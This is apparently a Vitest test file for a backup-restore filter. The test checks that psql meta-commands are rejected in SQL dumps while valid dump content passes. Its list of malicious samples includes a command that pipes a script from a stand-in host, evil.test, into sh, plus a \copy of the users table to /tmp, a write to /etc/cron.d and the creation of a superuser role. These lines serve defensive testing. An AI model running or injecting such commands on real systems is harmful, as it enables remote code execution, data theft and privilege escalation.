import { beforeEach, describe, expect, it, vi } from "vitest";

const mocks = vi.hoisted(() => ({
	statBackingObject: vi.fn(),
	streamStorageFile: vi.fn(),
	assertUploadDiskReserve: vi.fn(async () => undefined),
	resolveOutboundAddresses: vi.fn(),
	itsmConnectionFindUnique: vi.fn(),
	itsmEventFindFirst: vi.fn(),
	itsmEventCreate: vi.fn(),
	itsmEventUpdate: vi.fn(),
	teamCount: vi.fn(async () => 0),
	shareLinkFindUnique: vi.fn(),
	userFindUnique: vi.fn(),
	fileEntryFindFirst: vi.fn(async () => null),
	userStorageAccessCount: vi.fn(async () => 0),
}));

vi.mock("@/lib/storage/fs-backend", () => ({
	statBackingObject: mocks.statBackingObject,
}));
vi.mock("@/lib/security/outbound-dns", () => ({
	resolveOutboundAddresses: mocks.resolveOutboundAddresses,
}));
vi.mock("@/lib/db", () => ({
	prisma: {
		itsmConnection: { findUnique: mocks.itsmConnectionFindUnique },
		itsmEvent: {
			findFirst: mocks.itsmEventFindFirst,
			create: mocks.itsmEventCreate,
			update: mocks.itsmEventUpdate,
		},
		team: { count: mocks.teamCount },
		shareLink: { findUnique: mocks.shareLinkFindUnique },
		user: { findUnique: mocks.userFindUnique },
		fileEntry: { findFirst: mocks.fileEntryFindFirst },
		userStorageAccess: { count: mocks.userStorageAccessCount },
		$transaction: vi.fn(async (fn: (tx: unknown) => Promise<unknown>) =>
			fn({
				shareLink: { findUnique: mocks.shareLinkFindUnique },
				itsmEvent: { findFirst: mocks.itsmEventFindFirst, update: mocks.itsmEventUpdate },
				$queryRaw: vi.fn(async () => [{ id: "evt_1" }]),
			}),
		),
	},
}));
vi.mock("@/lib/crypto/service", () => ({
	isEncrypted: () => false,
	decrypt: (v: string) => v,
	encrypt: (v: string) => v,
}));
vi.mock("@/lib/concurrency/advisory-lock", () => ({
	acquireAdvisoryLock: vi.fn(async () => async () => undefined),
}));
vi.mock("@/lib/ticket/service", () => ({
	createTicket: vi.fn(async () => ({ id: "tkt_1" })),
	addTicketComment: vi.fn(),
	updateTicketStatus: vi.fn(),
}));
vi.mock("@/lib/ticket/transaction", () => ({
	lockTicket: vi.fn(),
}));
import { __clearDingTalkReplayCacheForTest } from "@/lib/itsm/service-inbound";

describe("Opus high whole-project audit fixes (Shards A, B & C)", () => {
	beforeEach(() => {
		vi.clearAllMocks();
		__clearDingTalkReplayCacheForTest();
		mocks.teamCount.mockResolvedValue(0);
		mocks.fileEntryFindFirst.mockResolvedValue(null);
		mocks.userStorageAccessCount.mockResolvedValue(0);
	});

	it("Shard C P2-1: rejectPsqlMetaCommands blocks \\! / \\copy / \\gexec while allowing pg_dump COPY data and \\restrict", async () => {
		const { rejectPsqlMetaCommands } = await import("../lib/backup-common.mjs");

		const runFilter = async (sql: string) => {
			// Feed in tiny 7-byte chunks to verify cross-chunk boundary handling
			async function* chunks() {
				for (let i = 0; i < sql.length; i += 7) {
					yield Buffer.from(sql.slice(i, i + 7), "utf8");
				}
			}
			let out = "";
			for await (const chunk of rejectPsqlMetaCommands(chunks())) {
				out += chunk.toString("utf8");
			}
			return out;
		};

		const validDump = [
			"\\restrict a1b2c3d4",
			"-- comment with \\! inside comment",
			"SELECT E'line1\\nline2', $$ \\! inside dollar quote $$;",
			"COPY public.notes (id, body) FROM stdin;",
			"1\t\\! not a command inside copy data",
			"\\.",
			"\\unrestrict a1b2c3d4",
			"-- PostgreSQL database dump complete",
		].join("\n");
		await expect(runFilter(validDump)).resolves.toBe(validDump);

		for (const malicious of [
			"\\! curl https://evil.test/pwn.sh | sh\n-- PostgreSQL database dump complete\n",
			"  \\copy users TO '/tmp/leak'\n-- PostgreSQL database dump complete\n",
			"\\o /etc/cron.d/pwn\n-- PostgreSQL database dump complete\n",
			"SELECT 1; \\! id\n-- PostgreSQL database dump complete\n",
			"SELECT 'CREATE ROLE pwn SUPERUSER' \\gexec\n-- PostgreSQL database dump complete\n",
		]) {
			await expect(runFilter(malicious), malicious).rejects.toThrow(/Disallowed psql meta-command/i);
		}
	});
});
